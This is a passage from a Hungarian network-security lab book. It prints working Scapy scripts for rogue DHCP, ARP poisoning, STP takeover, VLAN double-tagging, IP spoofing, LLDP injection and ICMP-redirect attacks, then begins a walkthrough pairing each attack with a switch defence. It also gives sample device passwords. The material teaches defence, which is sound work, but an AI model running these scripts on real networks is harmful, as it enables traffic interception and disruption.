    return dict(x for x in pkt[DHCP].options if isinstance(x, tuple))


def handle_dhcp(pkt, iface, rogue_ip, gateway_ip):
    if not pkt.haslayer(UDP) or pkt[UDP].dport != 67 or not pkt.haslayer(BOOTP):
        return
    opts = _dhcp_options(pkt)
    msg_type = opts.get("message-type")
    if msg_type not in (1, 3):  # 1=DISCOVER, 3=REQUEST
        return

    cli_mac = pkt[Ether].src
    offer_ip = assigned.setdefault(cli_mac, POOL[len(assigned) % len(POOL)])

    # Only ACK requests that select us (or renew our offered IP).
    if msg_type == 3:
        requested = opts.get("requested_addr") or pkt[BOOTP].ciaddr or offer_ip
        server_id = opts.get("server_id")
        if server_id and str(server_id) != rogue_ip:
            return
        if str(requested) != offer_ip:
            return
        reply_type = 5  # ACK
        label = "ACK"
    else:
        reply_type = 2  # OFFER
        label = "OFFER"

    # Broadcast reply is safest before the client has an accepted lease.
    resp = (Ether(src=mac_of(iface), dst="ff:ff:ff:ff:ff:ff") /
            IP(src=rogue_ip, dst="255.255.255.255") / UDP(sport=67, dport=68) /
            BOOTP(op=2, yiaddr=offer_ip, siaddr=rogue_ip,
                  chaddr=pkt[BOOTP].chaddr, xid=pkt[BOOTP].xid, flags=pkt[BOOTP].flags) /
            DHCP(options=[("message-type", reply_type), ("server_id", rogue_ip),
                          ("subnet_mask", "255.255.255.0"),
                          ("router", gateway_ip),
                          ("name_server", gateway_ip),
                          ("lease_time", 3600), "end"]))
    sendp(resp, verbose=0, iface=iface)
    print(f"[+] {label} sent to {cli_mac} -> {offer_ip} gw={gateway_ip} "
          f"dns={gateway_ip} (server={rogue_ip})")


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    iface_ip = ip_of(iface)
    rogue_ip = sys.argv[2] if len(sys.argv) > 2 else iface_ip
    gateway_ip = sys.argv[3] if len(sys.argv) > 3 else rogue_ip
    if not rogue_ip or rogue_ip == "0.0.0.0":
        print("[HIBA] Nem sikerült felismerni az interfész IP-címét. "
              "Add meg a rogue_ip-t paraméterként.", file=sys.stderr)
        sys.exit(1)
    print(f"[*] Rogue DHCP figyel a(z) {iface} interfészen ({iface_ip}).")
    print(f"[*] gw/dns={gateway_ip}, server_id={rogue_ip}. Ctrl+C a leállításhoz.")
    try:
        sniff_forever(iface=iface, filter="udp and (port 67 or 68)",
                      prn=lambda pkt: handle_dhcp(pkt, iface, rogue_ip, gateway_ip))
    except KeyboardInterrupt:
        print("\n[!] Leállítva.")


if __name__ == "__main__":
    main()
```

### 19.5 `arp_spoof.py` — ARP poisoning / kétirányú MITM (5. fázis)

Mire használod: az áldozat és a gateway felé is a saját MAC-címét hazudja → a kétirányú forgalom rajta megy át.

``` python
#!/usr/bin/env python3
r"""Kétirányú ARP poisoning: az áldozat és a gateway felé is azt hazudjuk,
hogy a másik MAC-címe a miénk. Így a kétirányú forgalom rajtunk át megy (MITM).

Futtatás (Linux/macOS): sudo python arp_spoof.py eth0 <PC-V-IP> 172.16.10.1
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\arp_spoof.py "Ethernet" <PC-V-IP> 172.16.10.1

A <PC-V-IP> értékét a PC-V-n olvasd le (Linux: ip addr show, Windows: ipconfig);
a DHCP-pool miatt a PC-V címe nem garantáltan .20.
"""
import sys, time
from scapy.all import ARP, send, arping, conf

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges


def get_mac(ip, iface):
    ans, _ = arping(ip, iface=iface, verbose=0)
    if not ans:
        raise ValueError(f"Nem sikerült feloldani a(z) {ip} MAC-címét — "
                         f"ellenőrizd az interfészt és a VLAN-t.")
    return ans[0][1].src


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    victim = sys.argv[2] if len(sys.argv) > 2 else None
    gateway = sys.argv[3] if len(sys.argv) > 3 else None
    if not victim or not gateway:
        print("[HIBA] Hiányzó az áldozat vagy a gateway IP-címe. "
              "Használat: python arp_spoof.py <iface> <victim_ip> <gateway_ip>",
              file=sys.stderr)
        sys.exit(1)
    conf.iface = iface
    try:
        vmac, gmac = get_mac(victim, iface), get_mac(gateway, iface)
    except ValueError as e:
        print(f"[HIBA] {e}", file=sys.stderr)
        sys.exit(1)
    print(f"[*] áldozat {victim} @ {vmac} | gw {gateway} @ {gmac}")
    try:
        while True:
            send(ARP(op=2, pdst=victim, psrc=gateway, hwdst=vmac), verbose=0, iface=iface)
            send(ARP(op=2, pdst=gateway, psrc=victim, hwdst=gmac), verbose=0, iface=iface)
            time.sleep(2)
    except KeyboardInterrupt:
        print("[*] Takarítás: eredeti ARP-k visszaállítása...")
        send(ARP(op=2, pdst=victim, psrc=gateway, hwdst=vmac, hwsrc=gmac),
             count=3, verbose=0, iface=iface)
        send(ARP(op=2, pdst=gateway, psrc=victim, hwdst=gmac, hwsrc=vmac),
             count=3, verbose=0, iface=iface)


if __name__ == "__main__":
    main()
```

### 19.6 `stp_takeover.py` — STP manipuláció (6. fázis)

Mire használod: 0 prioritású (superior) BPDU-kat küld, hogy a támadó legyen a root bridge.

``` python
#!/usr/bin/env python3
r"""0 prioritású BPDU-k küldése — a támadó igyekszik root bridge-gé válni.
A BPDU Guard emiatt err-disabled állapotba teszi a portot.

Futtatás (Linux/macOS): sudo python stp_takeover.py eth0
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\stp_takeover.py "Ethernet"

Megjegyzés: a BPDU 802.3/LLC keret (hosszmezővel, nem EtherType-tal),
ezért a Dot3 + LLC + Raw rétegeket használjuk.
"""
import sys, time
from scapy.all import Dot3, LLC, Raw, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges


def stp_config_bpdu(root_id, bridge_id):
    """IEEE 802.1D Config BPDU — 35 bájt: 5 fejléc + 8 + 4 + 8 + 2 + 8."""
    header = b"\x00\x00"       # protocol identifier
    header += b"\x00"          # protocol version
    header += b"\x00"          # BPDU type = config
    header += b"\x00"          # flags
    path_cost = b"\x00\x00\x00\x00"  # 4 bájt (nem 2!)
    # Message Age = 0 (root által generált BPDU), Max Age = 20, Hello = 4,
    # Forward Delay = 10. A 20-as Message Age-t a hidak elutasíthatják.
    timers = b"\x00\x00\x14\x00\x04\x00\x0a\x00"
    bpdu = header + root_id + path_cost + bridge_id + b"\x80\x01" + timers
    assert len(bpdu) == 35
    return bpdu


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    att_mac = mac_of(iface)
    bid = b"\x00\x00" + bytes.fromhex(att_mac.replace(":", ""))
    # Dot3: 802.3 hosszmező (0x0026), nem EtherType 0x9000 — a Cisco STP
    # 802.3/LLC keretet vár, különben figyelmen kívül hagyhatja a BPDU-t.
    frame = (Dot3(dst="01:80:c2:00:00:00", src=att_mac) /
             LLC(dsap=0x42, ssap=0x42, ctrl=3) /
             Raw(stp_config_bpdu(bid, bid)))
    print("[*] Rogue superior BPDU-k küldése (priority 0)... Ctrl+C a leállításhoz.")
    try:
        while True:
            sendp(frame, verbose=0, iface=iface)
            time.sleep(2)
    except KeyboardInterrupt:
        print("[!] Leállítva. Nézd: 'show spanning-tree root' + syslog.")


if __name__ == "__main__":
    main()
```

### 19.7 `vlan_hop_recon.py` — DTP/VLAN hopping felderítés (7. fázis)

Mire használod: DTP- és 802.1Q-kereteket figyel; a DTP jelenlése azt jelenti, hogy az egyeztetés be van kapcsolva, de a statikus access portból nem lesz trunk.

``` python
#!/usr/bin/env python3
r"""DTP-keretek figyelése: a DTP jelenléte azt jelenti, hogy az egyeztetés be van kapcsolva.
A baseline Fa0/3 'static access' módja miatt DTP-t küldhet, de trunkká nem egyeztethető.

Futtatás (Linux/macOS): sudo python attacker/vlan_hop_recon.py eth0
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\vlan_hop_recon.py "Ethernet"

Az interfész opcionális: megadás nélkül az első nem-loopback interfészt használja.
"""
import sys
from scapy.all import sniff, Ether, SNAP, Dot1Q

from _common import pick_iface, sniff_forever, ensure_utf8_stdout, ensure_privileges

def show(pkt):
    # DTP: 802.2 LLC/SNAP, Cisco OUI, PID 0x2004 (dst 01:00:0c:cc:cc:cc)
    if pkt.haslayer(SNAP) and pkt[SNAP].code == 0x2004:
        print("[!] DTP-keret látva — a DTP egyeztetés be van kapcsolva "
              "(a port jelenleg static access, ezért nem trunkolható)!")
        print(pkt.summary())
    elif pkt.haslayer(Dot1Q) or (Ether in pkt and pkt[Ether].type == 0x8100):
        print("[!] Tagged 802.1Q-forgalom érkezik az access porton:")
        print(pkt.summary())

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    print(f"[*] DTP- és 802.1Q-megfigyelés a(z) {iface}-n, Ctrl+C a leállításhoz...")
    sniff_forever(iface=iface, prn=show,
                  filter="ether dst 01:00:0c:cc:cc:cc or ether proto 0x8100")

if __name__ == "__main__":
    main()
```

### 19.8 `cdp_telnet_recon.py` — CDP lehallgatás + Telnet-próba (8. fázis)

Mire használod: passzívan gyűjti a CDP-infót (platform, port, IOS-verzió) és megpróbál Telnettel csatlakozni.

``` python
#!/usr/bin/env python3
r"""CDP-üzenetek passzív lehallgatása (platform, port, IOS-verzió) + Telnet-próba.

Futtatás (Linux/macOS): sudo python attacker/cdp_telnet_recon.py eth0 10.0.99.1
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\cdp_telnet_recon.py "Ethernet" 10.0.99.1
"""
import socket, sys
from scapy.all import Ether, SNAP
from scapy.contrib.cdp import (CDPMsgDeviceID, CDPMsgPlatform,
                               CDPMsgPortID, CDPMsgSoftwareVersion)

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges, sniff_for

def is_cdp(pkt):
    # CDP: 802.2 LLC/SNAP, Cisco OUI, PID 0x2000 (dst 01:00:0c:cc:cc:cc)
    return pkt.haslayer(SNAP) and pkt[SNAP].code == 0x2000

def _text(value):
    """CDP ASCII-TLV-k szöveges megjelenítése."""
    return value.decode("utf-8", "replace") if isinstance(value, bytes) else str(value)


def parse_cdp(pkt):
    eth = pkt[Ether]
    print(f"[+] CDP-keret: {eth.src} -> {eth.dst}, {len(pkt)} bájt")
    for label, layer, field in (
        ("Eszköz", CDPMsgDeviceID, "val"),
        ("Platform", CDPMsgPlatform, "val"),
        ("IOS verzió", CDPMsgSoftwareVersion, "val"),
        ("Port", CDPMsgPortID, "iface"),
    ):
        tlv = pkt.getlayer(layer)
        if tlv is not None:
            print(f"    {label}: {_text(getattr(tlv, field))}")

def telnet_probe(ip):
    print(f"[*] Telnet-próba: {ip}:23 ...")
    try:
        s = socket.create_connection((ip, 23), timeout=3)
    except (socket.timeout, ConnectionRefusedError, OSError):
        print("[+] Telnet zárva/elutasítva — jó.")
        return
    # A kapcsolat felépülése önmagában NYITOTT portot jelent — a banner
    # hiánya vagy késése nem állítható zárt portként (8. fázis).
    with s:
        print(f"[!] NYITOTT TELNET: {ip}:23 kapcsolódott")
        try:
            banner = s.recv(100)
            if banner:
                print(f"    Banner: {banner!r}")
        except (socket.timeout, OSError):
            print("    (banner nem érkezett — a port így is nyitott)")

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    mgmt_ip = sys.argv[2] if len(sys.argv) > 2 else None
    if mgmt_ip:
        telnet_probe(mgmt_ip)
    print(f"[*] CDP-figyelés a(z) {iface}-n (30 mp)...")
    sniff_for(30, iface=iface, lfilter=is_cdp, prn=parse_cdp)

if __name__ == "__main__":
    main()
```

### 19.9 `vlan_double_tag.py` — 802.1Q double-tagging (9. fázis)

Mire használod: dupla VLAN-címkével keretet juttat a VLAN 20-ba (a PC-W felé). Egyirányú támadás.

``` python
#!/usr/bin/env python3
r"""Külső tag = a trunk natív VLAN-ja (a trunkon lecsúszik), belső tag = cél-VLAN.
A második switch a BELSŐ taget értelmezi → a keret bejut a másik VLAN-ba.
Egyirányú támadás: a válasz nem tud visszajutni.

A külső címke alapértelmezése 10, mert a támadó az S1 Fa0/3-on (access VLAN 10)
van, és az S1↔S2 trunk (Fa0/24) natív VLAN-ja szintén 10 a sebezhető baseline-ban.
A klasszikus double-tagginghez ezeknek meg kell egyezniük; a 9. fázis védelme
a natív VLAN-t 999-re változtatja, ami elrontja a támadást.

Futtatás (Linux/macOS): sudo python attacker/vlan_double_tag.py eth0 172.16.20.10 [outer] [inner]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\vlan_double_tag.py "Ethernet" 172.16.20.10 [outer] [inner]
"""
import sys
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    target = sys.argv[2] if len(sys.argv) > 2 else "172.16.20.10"
    outer = int(sys.argv[3]) if len(sys.argv) > 3 else 10    # trunk natív VLAN-ja = a támadó access VLAN-ja
    inner = int(sys.argv[4]) if len(sys.argv) > 4 else 20    # áldozat VLAN-ja
    conf.iface = iface
    att_mac = mac_of(iface)
    frame = (Ether(dst="aa:aa:aa:aa:aa:aa", src=att_mac) /
             Dot1Q(vlan=outer) / Dot1Q(vlan=inner) /
             IP(src="172.16.10.66", dst=target) / ICMP(type=8, id=0x1234))
    print(f"[*] Double-tagged keretek: outer={outer}, inner={inner}, dst={target}")
    print("[*] Figyeld a PC-W-t (VLAN 20): Linux/macOS: tcpdump -i <iface> icmp; "
          "Windows: Wireshark szűrő 'icmp'.")
    for _ in range(10):
        sendp(frame, verbose=0, iface=iface)
    print("[!] Kész. Az S2-n a 'show interfaces trunk' megmutatja a natív VLAN-t.")

if __name__ == "__main__":
    main()
```

### 19.10 `ip_spoof.py` — IP spoofing (10. fázis)

Mire használod: hamis forrás-IP-jű csomagot küld; ezt csak az IP Source Guard fogja meg (a DHCP snooping önmagában nem).

``` python
#!/usr/bin/env python3
r"""Hamis forrás-IP-jű csomagok injektálása.
Fontos: a keret a támadó VALÓDI MAC-jét hordozza, de hamis forrás-IP-t —
a DHCP Snooping önmagában nem fogja meg, csak az IP Source Guard.

Futtatás (Linux/macOS): sudo python attacker/ip_spoof.py eth0 172.16.10.50 [dst]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\ip_spoof.py "Ethernet" 172.16.10.50 [dst]
"""
import sys, time
from scapy.all import Ether, IP, UDP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    spoofed = sys.argv[2] if len(sys.argv) > 2 else "172.16.10.50"
    dst = sys.argv[3] if len(sys.argv) > 3 else "172.16.10.1"
    conf.iface = iface
    att_mac = mac_of(iface)
    pkt = (Ether(src=att_mac, dst="ff:ff:ff:ff:ff:ff") /
           IP(src=spoofed, dst=dst, ttl=64) / UDP(sport=44444, dport=53))
    print(f"[*] Spoofolt csomagok: forrás-IP={spoofed}, valós MAC={att_mac}")
    for _ in range(10):
        sendp(pkt, verbose=0, iface=iface)
        time.sleep(0.2)
    print(f"[!] 10 csomag elküldve. Nézd: 'show ip verify source' — a DHCP snooping "
          f"binding-táblában NEM szerepelhet a {spoofed} cím.")

if __name__ == "__main__":
    main()
```

### 19.11 `lldp_recon.py` — LLDP felderítés + hamis LLDPDU (11. fázis)

Mire használod: LLDPDU-kat gyűjt (rendszernév, port, menedzsment-IP), és opcionálisan hamis LLDP-bejegyzést injektál.

``` python
#!/usr/bin/env python3
r"""LLDPDU-k passzív gyűjtése (rendszernév, port, képességek, menedzsment-IP),
plusz opcionálisan HAMIS LLDP-bejegyzés injektálása.
LLDP: IEEE-szabvány, ethertype 0x88CC, multicast 01:80:c2:00:00:0e.

Futtatás (Linux/macOS): sudo python attacker/lldp_recon.py eth0 [--inject]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\lldp_recon.py "Ethernet" [--inject]
"""
import sys
from scapy.all import Ether, sendp, conf
from scapy.contrib.lldp import (LLDPDUManagementAddress, LLDPDUPortID,
                                LLDPDUSystemCapabilities, LLDPDUSystemName)

from _common import (pick_iface, mac_of, ensure_utf8_stdout,
                     ensure_privileges, sniff_for)

LLDP_DST, LLDP_ETHTYPE = "01:80:c2:00:00:0e", 0x88CC


def tlv(tlv_type, payload):
    """LLDP TLV fejléc: 7 bit típus + 9 bit hossz, 16 bitben csomagolva."""
    if len(payload) > 511:
        raise ValueError("Túl hosszú LLDP TLV payload")
    return ((tlv_type << 9) | len(payload)).to_bytes(2, "big") + payload


def build_fake_lldp(our_mac):
    chassis = tlv(1, b"\x04" + bytes.fromhex(our_mac.replace(":", "")))
    port = tlv(2, b"\x03" + b"Fa0/8")       # subtype 3 = interface name
    ttl = tlv(3, b"\x00\x78")               # 120 másodperc
    return chassis + port + ttl + tlv(0, b"")  # End-of-LLDPDU: 00 00

def _as_text(value):
    """LLDP ASCII-TLV-k szöveges megjelenítése (a Scapy néha hex-stringet ad)."""
    if isinstance(value, str) and ":" in value:
        try:
            value = bytes.fromhex(value.replace(":", ""))
        except ValueError:
            return value
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace").rstrip("\x00")
    return str(value)


def _format_ip(addr):
    """IPv4 menedzsment-cím szöveges alakja; más típusnál hex/ASCII."""
    if isinstance(addr, bytes) and len(addr) == 4:
        return ".".join(str(octet) for octet in addr)
    return _as_text(addr) or "(nincs)"


def show_lldp(pkt):
    print(f"[+] LLDPDU látva: {pkt[Ether].src}, {len(pkt)} bájt")
    name = pkt.getlayer(LLDPDUSystemName)
    if name is not None:
        print(f"    Rendszernév: {_as_text(name.system_name)}")
    port = pkt.getlayer(LLDPDUPortID)
    if port is not None:
        print(f"    Port: {_as_text(port.id)}")
    caps = pkt.getlayer(LLDPDUSystemCapabilities)
    if caps is not None:
        enabled = [field.name for field in caps.fields_desc
                   if field.name.endswith("_enabled") and getattr(caps, field.name, 0)]
        print(f"    Képességek: {', '.join(enabled) or 'nincs'}")
    mgmt = pkt.getlayer(LLDPDUManagementAddress)
    if mgmt is not None:
        print(f"    Menedzsment-IP: {_format_ip(mgmt.management_address)}")
    print("    Payload (első 64 bájt):", bytes(pkt)[:64].hex())


def iface_arg(args):
    """A kapcsolók (`--inject`) nem interfésznév: az első nem-flag argumentum."""
    return next((a for a in args if not a.startswith("--")), None)


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(iface_arg(sys.argv[1:]))
    conf.iface = iface
    our_mac = mac_of(iface)
    if "--inject" in sys.argv:
        frame = Ether(dst=LLDP_DST, src=our_mac, type=LLDP_ETHTYPE) / \
                build_fake_lldp(our_mac)
        print(f"[*] Hamis LLDPDU injektálása (chassis = {our_mac})...")
        for _ in range(5):
            sendp(frame, verbose=0, iface=iface)
    print(f"[*] LLDP-figyelés a(z) {iface}-n 30 mp-ig...")
    sniff_for(30, iface=iface,
              lfilter=lambda p: Ether in p and p[Ether].type == LLDP_ETHTYPE,
              prn=show_lldp)

if __name__ == "__main__":
    main()
```

### 19.12 `icmp_redirect.py` — Gateway MITM ICMP redirecten át (12. fázis)

Mire használod: az áldozatnak azt hazudja, hogy a gateway a támadón át érhető el.

``` python
#!/usr/bin/env python3
r"""Gateway MITM ICMP Redirect-del: az áldozatnak azt hazudjuk, hogy a gateway
a támadón át érhető el egy adott cél felé.

Futtatás (Linux/macOS): sudo python attacker/icmp_redirect.py eth0 <victim_ip> <gateway_ip> [prefix]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\icmp_redirect.py "Ethernet" <victim_ip> <gateway_ip> [prefix]

A [prefix] opcionális, alapértelmezése 8.8.8.8/32 — ez a könyvben használt
`ip route get 8.8.8.8` megfigyelésnek megfelelő cél. Más célhoz add meg
4. argumentumként (pl. 203.0.113.5/32).

Megjegyzés: a demonstrációhoz az áldozat VM-en engedélyezni kell a redirecteket.
Linux: sudo sysctl -w net.ipv4.conf.all.accept_redirects=1
macOS/Windows: használj Linux áldozat VM-et a 12. fázishoz (lásd a könyv 22. részét).
"""
import sys, time
from scapy.all import Ether, IP, ICMP, sendp, conf, arping

from _common import pick_iface, mac_of, ip_of, ensure_utf8_stdout, ensure_privileges

def resolve(ip, iface):
    ans, _ = arping(ip, iface=iface, verbose=0)
    if not ans:
        raise ValueError(f"Nem sikerült feloldani a(z) {ip} MAC-címét — "
                         f"ellenőrizd az interfészt és a VLAN-t.")
    return ans[0][1].src

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    victim = sys.argv[2] if len(sys.argv) > 2 else None
    gateway = sys.argv[3] if len(sys.argv) > 3 else None
    if not victim or not gateway:
        print("[HIBA] Hiányzó az áldozat vagy a gateway IP-címe. Használat: "
              "python icmp_redirect.py <iface> <victim_ip> <gateway_ip> [prefix]",
              file=sys.stderr)
        sys.exit(1)
    prefix = sys.argv[4] if len(sys.argv) > 4 else "8.8.8.8/32"
    conf.iface = iface
    try:
        vmac = resolve(victim, iface)
    except ValueError as e:
        print(f"[HIBA] {e}", file=sys.stderr)
        sys.exit(1)
    att_ip = ip_of(iface)
    if not att_ip or att_ip == "0.0.0.0":
        print("[HIBA] A támadó interfésznek nincs érvényes IPv4 címe "
              "(0.0.0.0) — ellenőrizd a hálózati beállításokat.", file=sys.stderr)
        sys.exit(1)
    target_ip = prefix.split("/")[0]
    pkt = (Ether(src=mac_of(iface), dst=vmac) /
           IP(src=gateway, dst=victim) /              # "a gateway-től"
           ICMP(type=5, code=1, gw=att_ip) /          # redirect host, a támadón át
           IP(src=victim, dst=target_ip))
    print(f"[*] ICMP redirectek: {victim} felé, a gateway-nek kiadva magunkat ({gateway})...")
    try:
        for _ in range(20):
            sendp(pkt, verbose=0, iface=iface)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    print("[!] A PC-V-n a platformnak megfelelő route-paranccsal nézheted meg "
          "(Linux: ip route, macOS: netstat -rn, Windows: route print).")

if __name__ == "__main__":
    main()
```

------------------------------------------------------------------------

# IV. RÉSZ — A labor végigjátszása lépésről lépésre

Innentől a könyv feltételezi, hogy a II. és III. rész készen van: a venv aktív (a parancssor elején ott a `(.venv)`), a csomagok telepítve, és a fájlok (`inventory.yml`, `configs/`, `push_config.py`, `verify.py`, `attacker/`) a helyükön vannak.

> **A labor ritmusa minden fázisban ugyanaz — jegyezd meg:**\
> **(1) Támadás futtatása** → **(2) Megfigyelés** (mit okozott) → **(3) Védelem feltöltése** → **(4) Újratámadás** (most már elhiúsul).

## 20. Előkészítés: az eszközök elérhetővé tétele

A `push_config.py` **SSH-n** jelentkezik be az eszközökre (netmiko), ezért S1, S2 és R1 már az **első feltöltés előtt** elérhető kell legyen a menedzsment-VLAN-on (VLAN 99).

**20.1 — Egyszeri kézi alapbeállítás az eszköz konzoljáról.** Ezt a switch/router fizikai (vagy emulátoros) konzolján gépeled be, nem a PC-A-n. Switchenként/routerenként egyszer kell:

``` cisco
enable
configure terminal
hostname R1
ip domain-name lab.local
enable secret cisco123
username admin privilege 15 secret cisco123
crypto key generate rsa modulus 1024
interface GigabitEthernet 0/1
 no shutdown
interface GigabitEthernet 0/1.99
 encapsulation dot1Q 99
 ip address 10.0.99.254 255.0.0.0
 no shutdown
exit
line vty 0 4
 login local
 transport input telnet ssh
end
write memory
```

``` cisco
enable
configure terminal
hostname S1
ip domain-name lab.local
enable secret cisco123
username admin privilege 15 secret cisco123
crypto key generate rsa modulus 1024
vlan 99
exit
interface vlan 99
 ip address 10.0.99.1 255.0.0.0
 no shutdown
interface FastEthernet 0/2
 switchport mode access
 switchport access vlan 99
interface FastEthernet 0/24
 switchport mode trunk
interface GigabitEthernet 0/1
 switchport mode trunk
exit
line vty 0 4
 login local
 transport input telnet ssh
end
write memory
```

``` cisco
enable
configure terminal
hostname S2
ip domain-name lab.local
enable secret cisco123
username admin privilege 15 secret cisco123
crypto key generate rsa modulus 1024
vlan 99
exit
interface vlan 99
 ip address 10.0.99.2 255.0.0.0
 no shutdown
interface FastEthernet 0/24
 switchport mode trunk
exit
line vty 0 4
 login local
 transport input telnet ssh
end
write memory
```

> A `username`/`secret` (`admin` / `cisco123`) egyeznie kell az `inventory.yml`-ben megadottal. **A `cisco123` csak példajelszó — éles eszközön cseréld le, és az `inventory.yml`-ben is írd át.**

**20.2 — Elérhetőség ellenőrzése a PC-A-ról.** A PC-A terminálján (aktív venv-vel):

``` bash
ping 10.0.99.1
ping 10.0.99.2
ping 10.0.99.254
```

Ha mindhárom válaszol, mehet a feltöltés. Ha nem: lásd a 27. hibakeresési gyorslistát.

## 21. 0. lépés — a sebezhető baseline feltöltése

A baseline a **védtelen kiinduló állapot**: minden védelem KI, az eszközök elérhetők, és a vty-sorokon a Telnet is nyitva (hogy a 8. fázis demózható legyen). Töltsd fel:

``` bash
python push_config.py inventory.yml configs/baseline.yml
```

**Elvárt eredmény:** S1, S2, R1 elérhető SSH-n ÉS Telneten, egyetlen védelem sincs aktív. Gyors ellenőrzés:

``` bash
ssh admin@10.0.99.1
```

majd az eszközön:

```text
show running-config | section line vty
```

A kimenetben szerepelnie kell: `transport input telnet ssh`. Ezzel a labor **készen áll** — jöhet a 12 fázis.


> **Fázisonkénti reset és a MAC-cím (10. fázis).** Minden fázis előtt futtasd a `python push_config.py inventory.yml --prepare <N>` parancsot. A 10. fázistól (`--prepare 10` és az `ip-source-guard` feltöltésekor) a Python szkript **bekéri a PC-W NIC MAC-címét**: ezt a hallgató olvassa le a PC-W-n (`ip link show` / `ipconfig /all`), és írja be. A szkript statikus source-bindingként teszi be az S2 Fa0/1-re, így az `ip verify source` nem dobja el a PC-W jogos forgalmát.

## 22. 1–12. fázis — támadás → megfigyelés → védelem → újratámadás

**Külön terminálok kellenek (három szerepre):**

- **ATTACKER terminál** — a támadó gépen, a támadó szkriptekhez. Ezek raw socketet használnak, ezért Linux/macOS-en `sudo`, Windowson emelt szintű terminál kell. Az interfész platformfüggő: `eth0` / `en0` / `Ethernet` — ha nem adod meg, a szkript maga választja az első nem-loopback kártyát.
- **PC-A terminál** — az admin gépen, aktív venv-vel, a védelmek feltöltéséhez (`push_config.py`).
- **PC-V / PC-W terminál** — az áldozat/megfigyelő gépen a hatás nézéséhez (`tcpdump` Linux/macOS-en, Wireshark vagy `tshark` Windowson).

> **`sudo` és a venv (fontos a támadó szkripteknél!):** a `sudo` alapból kilép a venv-ből, így a `sudo python ...` a rendszer Pythonját futtatná, amelyben nincs scapy. A megoldás:
>
> Add meg a venv Pythonjának teljes útját — így nem kell a scapy-t rendszerszinten is telepíteni:
>
> ``` bash
> # Linux / macOS
> sudo .venv/bin/python attacker/mac_flood.py eth0 10000
> ```
>
> ``` powershell
> # Windows — emelt szintű PowerShellben a projekt gyökeréből
> & .\.venv\Scripts\python.exe attacker\mac_flood.py "Ethernet" 10000
> ```
>
> Az alábbi parancsok az egyszerűség kedvéért `sudo python ...` alakban szerepelnek (Linux/macOS) — Windowson a fenti PowerShell-formátumot használd. Ha „ModuleNotFoundError: scapy" hibát kapsz, ellenőrizd, hogy a venv Pythonját indítod-e.

> **Megfigyelés a PC-V/PC-W-n — Linux, macOS vagy Windows, ahogy neked kényelmes.** A támadás előtt, külön ablakban indítsd el a csomagfigyelőt:
>
> - **Linuxon / macOS-en (tcpdump):**
>
>   ``` bash
>   sudo tcpdump -i eth0 -n        # Linux (interface: eth0 / ens33 ...)
>   sudo tcpdump -i en0 -n        # macOS
>   ```
>
> - **Windowson (Wireshark):** indítsd el a **Wireshark**-ot → a felső listában **dupla kattintás a hálózati interfészre** (amelyik a laborhálózatra néz) → a rögzítés elindul. A felső **szűrő (Display filter)** mezőbe írhatsz szűrőt, pl. `arp`, `icmp`, `bootp` (DHCP), majd Enter. Parancssorból a Wireshark `tshark` eszközével ugyanez: `tshark -i <interfész>`.
>
> A könyv a megfigyelési lépéseket `tcpdump`-pal írja le; a megfelelő **Wireshark-szűrőt** fázisonként külön megadjuk. A támadó szkriptek **Linux, macOS és Windows** ATTACKER gépen is futnak (scapy + Npcap/libpcap esetén).

------------------------------------------------------------------------

### 1. fázis — MAC flood (CAM overflow) → Port Security

**(0) Előkészület:** jegyezd fel a gateway MAC‑címét: az R1-en `show interfaces GigabitEthernet0/1 | include Hardware` (a Gi0/1.10 subinterfész ugyanazt a MAC‑et használja), vagy a PC‑V-n `ping 172.16.10.1` után `arp -a` / `ip neigh`. A támadó szkript ezt automatikusan feloldja, és induláskor kiírja; opcionális 3. argumentumként (`sudo python attacker/mac_flood.py eth0 10000 <GW‑MAC>`) felülírható.

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/mac_flood.py eth0 10000
```

